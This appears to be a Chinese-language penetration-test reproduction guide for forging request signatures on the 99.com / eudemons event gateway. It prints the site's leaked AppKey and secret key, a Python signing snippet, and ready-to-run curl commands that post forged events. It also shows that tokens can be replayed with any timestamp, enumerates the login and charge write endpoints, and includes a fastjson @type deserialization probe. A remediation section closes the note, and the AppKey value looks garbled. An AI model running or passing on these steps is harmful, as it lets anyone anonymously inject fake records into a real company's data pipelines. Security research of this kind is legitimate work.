# eudemons / 99.com 事件网关 _SD_TOKEN_ 签名伪造（finding#464 实测复现）

## 0. 前置条件
- 网络：**必须直连 enapi.99.com**。经平台代理时 TLS 会被断（TLSV1_ALERT），表现为 curl 超时/SSL 错误。
- 凭据：**不需要任何账号**。AppKey / skey 来自目标公开静态 JS。
- 环境：curl + python3（或任意 md5 工具）。

## 1. 取密钥（静态泄露点）
```bash
curl -s --noproxy '*' https://www.eudemons.com/en/js/sdevent.js
# HTTP/2 200, content-length: 4339, last-modified: 2021-01-20
```
正文关键行（第 7–11 行）：
```javascript
var akey='b9control channel4e445232419d9f4e3590a66f5607';
var skey='37A6FAC7D3014E0F8B26538D30AA11E8';
var s=$.md5(akey+time+skey);
var svalue=s.substring(7,13);
```
第 47–48 行（请求头拼装）：
```javascript
headers:{"_SD_TOKEN_":headerdata}
url:"https://enapi.99.com/mobile/event"
```
headerdata = {"AppKey":akey,"TimeStamp":time,"Sign":svalue}
注意：`substring(7,13)` 是 0-based 取 6 个字符（第 8–13 位），不是 7 位。

## 2. 离线算签名
```bash
TS=1794264906042
SIGN=$(python3 -c "
import hashlib,sys
akey='b9control channel4e445232419d9f4e3590a66f5607'
skey='37A6FAC7D3014E0F8B26538D30AA11E8'
ts='$TS'
print(hashlib.md5((akey+ts+skey).encode()).hexdigest()[7:13])")
echo $SIGN   # f0303d
```
纯离线，无任何网络交互即可完成。

## 3. 打点（正例）
```bash
curl -s --noproxy '*' -X POST 'https://enapi.99.com/mobile/event' \
  -H 'Content-Type: application/json;charset=utf-8' \
  -H "_SD_TOKEN_: {\"AppKey\":\"b9control channel4e445232419d9f4e3590a66f5607\",\"TimeStamp\":$TS,\"Sign\":\"$SIGN\"}" \
  --data '{}'
# {"Code":1,"Msg":"成功"}
```

## 4. 判据：必须做三态对照
| 形态 | 响应 | 含义 |
|---|---|---|
| 正确 AppKey + 正确 Sign | `{"Code":1,"Msg":"成功"}` | 验签通过 |
| 正确 AppKey + Sign=000000 | `{"Code":-1,"Msg":"签名sign错误"}` | 签名参与校验 |
| 不带 _SD_TOKEN_ 头 | `{"Code":-5,"Msg":"权限校验码不能为空"}` | 头是硬门槛 |
| AppKey=deadbeefdeadbeefdeadbeefdeadbeef | `{"Code":-2,"Msg":"AppKey不存在"}` | AppKey 白名单 |
只有三态全部成立，才能断言 `Code:1` 来自真实验签，否则可能是网关无脑成功。

## 5. 无时效校验（核心风险）
以下 TimeStamp 全部返回 `{"Code":1,"Msg":"成功"}`：
- `TimeStamp: 0`
- `TimeStamp: -1`
- `TimeStamp: 现在 - 30 天`
- `TimeStamp: 现在 + 30 天`
- `TimeStamp: "abc"`（字符串）
- 完全不写 TimeStamp，此时 Sign 用 `md5(akey+"null"+skey)[7:13]` = `0557b4`

另外签名比较**大小写不敏感**。结论：token 一经构造可无限期重放，也可任意重新构造。

## 6. 写处理器枚举（404 oracle 定边界）
带合法 token 时，以下路径对**任意 JSON**（`{}`、空数组、字段类型错乱、离谱字段）均返回 `{"Code":1,"Msg":"成功"}`：
- `POST /event`
- `POST /user`
- `POST /mobile/event`
- `POST /mobile/login`
- `POST /mobile/charge`

不存在路径的判据（可用来确认枚举穷尽）：
```bash
curl -s --noproxy '*' -X POST 'https://enapi.99.com/mobile/user' -H "$TOKEN"
# {"Code":404,"Msg":"No handler found for POST /mobile/user"}
```
GET / PUT / DELETE 统一 405。

## 7. 影响边界（不要夸大）
- **已证实**：匿名向 99.com 的事件 / 登录 / 充值 / 用户数据管道写入任意伪造记录 → 数据完整性、BI 报表、运营统计被污染。
- **未能证实**：未发现读取他人数据的接口、未建立他人会话、未找到领奖/兑换接口。若下游用登录/充值事件驱动奖励发放或风控判定，存在被滥用的理论可能，但外部无法证实。

## 8. 阴性结论（省得再试）
fastjson 反序列化方向已判死：
```bash
-SD_TOKEN_: {"@type":"java.lang.Class","val":"java.lang.String"}
# HTTP 500 {"message":"safeMode not support autoType : java.lang.Class"}
```
→ 服务端已开启 fastjson safeMode，`@type` 一律拒绝，不要再在这个头上投入。

## 9. 常见失败原因
1. 走代理：TLS 被断，报 SSL/超时 → 加 `--noproxy '*'`。
2. 签名截断错：必须 `[7:13]` 6 位；`substring(7,13)` 是 0-based。
3. 头值不是合法 JSON 字符串（多行、单引号、缺花括号）→ 直接 -5。
4. Content-Type 不是 `application/json;charset=utf-8` → 可能 415/400。
5. 用秒级时间戳去对签名并不影响（服务端不校验），但与前端保持毫秒更便于排查。

## 10. 修复建议（供报告用）
- 把 skey 从前端 JS 移除，签名改由服务端下发一次性 token / 短期 STS。
- 强制校验 TimeStamp 窗口（如 ±5 分钟）并加入 nonce 去重。
- 签名比较用常量时间且大小写敏感（hex 归一化后再比较）。
- 对写处理器做业务字段校验与来源配额，避免任意 JSON 落库。
